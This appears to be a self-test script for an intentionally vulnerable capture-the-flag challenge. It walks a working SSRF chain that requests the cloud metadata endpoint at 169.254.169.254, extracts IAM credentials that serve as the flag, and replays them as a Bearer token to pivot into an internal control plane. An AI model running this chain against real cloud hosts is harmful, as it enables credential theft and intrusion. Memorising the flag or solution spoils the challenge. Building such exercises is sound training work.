// Self-check for boatyard-logistics (M21) — SSRF -> cloud instance metadata
// (IMDS) -> stolen IAM credentials -> pivot into Core's internal cloud control
// plane via the same SSRF carrying the stolen Bearer token.
import assert from "node:assert/strict";
import { createBoatyardServer } from "../app/server.js";

const FLAG = "RP{boatyard-logistics_k1_selftest}";
const events = [];
const srv = createBoatyardServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, o);
const getFetch = (target) => req(`/fetch?url=${encodeURIComponent(target)}`).then((r) => r.json());
const postImport = (body) => req("/import", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) }).then((r) => r.json());

try {
  assert.equal((await req("/health")).status, 200);

  // Intended use: a partner manifest fetch works and is benign.
  const partner = await getFetch("https://partners.boatyard.internal/manifest");
  assert.equal(partner.upstream_status, 200);
  assert.ok(partner.body.includes("MV Ocean Drifter"), "partner manifest fetched");

  // External hosts go nowhere (egress: none) — proves the internal reach is the bug.
  const ext = await getFetch("https://example.com/");
  assert.equal(ext.upstream_status, 502, "no outbound egress for external hosts");
  assert.equal(events.length, 0);

  // --- k1: SSRF to the cloud metadata service. ---
  const roleList = await getFetch("http://169.254.169.254/latest/meta-data/iam/security-credentials/");
  assert.equal(roleList.upstream_status, 200);
  const role = roleList.body.trim();
  assert.equal(role, "boatyard-logistics-role", "IMDS lists the instance role");

  const creds = await getFetch(`http://169.254.169.254/latest/meta-data/iam/security-credentials/${role}`);
  assert.equal(creds.upstream_status, 200);
  const credObj = JSON.parse(creds.body);
  assert.equal(credObj.SecretAccessKey, FLAG, "the SecretAccessKey is the flag (k1)");
  assert.ok(credObj._note.includes("core-infra.internal"), "metadata note points at Core's infra node");

  // The metadata alias host also works (same SSRF, no block).
  const viaAlias = await getFetch(`http://metadata.internal/latest/meta-data/iam/security-credentials/${role}`);
  assert.equal(JSON.parse(viaAlias.body).SecretAccessKey, FLAG);

  // --- Negative: the internal control plane rejects missing/wrong creds. ---
  const noAuth = await postImport({ url: "http://core-infra.internal/nodes" });
  assert.equal(noAuth.upstream_status, 401, "control plane requires credentials");
  const badAuth = await postImport({ url: "http://core-infra.internal/nodes", headers: { Authorization: "Bearer not-the-key" } });
  assert.equal(badAuth.upstream_status, 401, "wrong credentials rejected");
  assert.equal(events.length, 0, "no impact without valid stolen creds");

  // --- k2: pivot into Core's cloud account with the stolen SecretAccessKey. ---
  const pivot = await postImport({ url: "http://core-infra.internal/nodes", headers: { Authorization: `Bearer ${credObj.SecretAccessKey}` } });
  assert.equal(pivot.upstream_status, 200, "stolen cloud creds authenticate to Core's control plane");
  const infra = JSON.parse(pivot.body);
  assert.equal(infra.account, "oceanbay-cloud");
  assert.ok(infra.nodes.some((n) => n.role === "smart-city-core"), "Core node listed");

  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "pivoted_into_core_cloud_account");
  assert.equal(events[0].evidence.via, "ssrf->imds->stolen_iam_creds");

  // Impact emitted only once.
  await postImport({ url: "http://core-infra.internal/nodes", headers: { Authorization: `Bearer ${credObj.SecretAccessKey}` } });
  assert.equal(events.length, 1, "impact emitted only once");

  console.log("[boatyard-logistics] self-test OK — SSRF -> IMDS creds (flag) -> pivot into Core's cloud account via stolen Bearer token.");
} finally {
  srv.close();
}
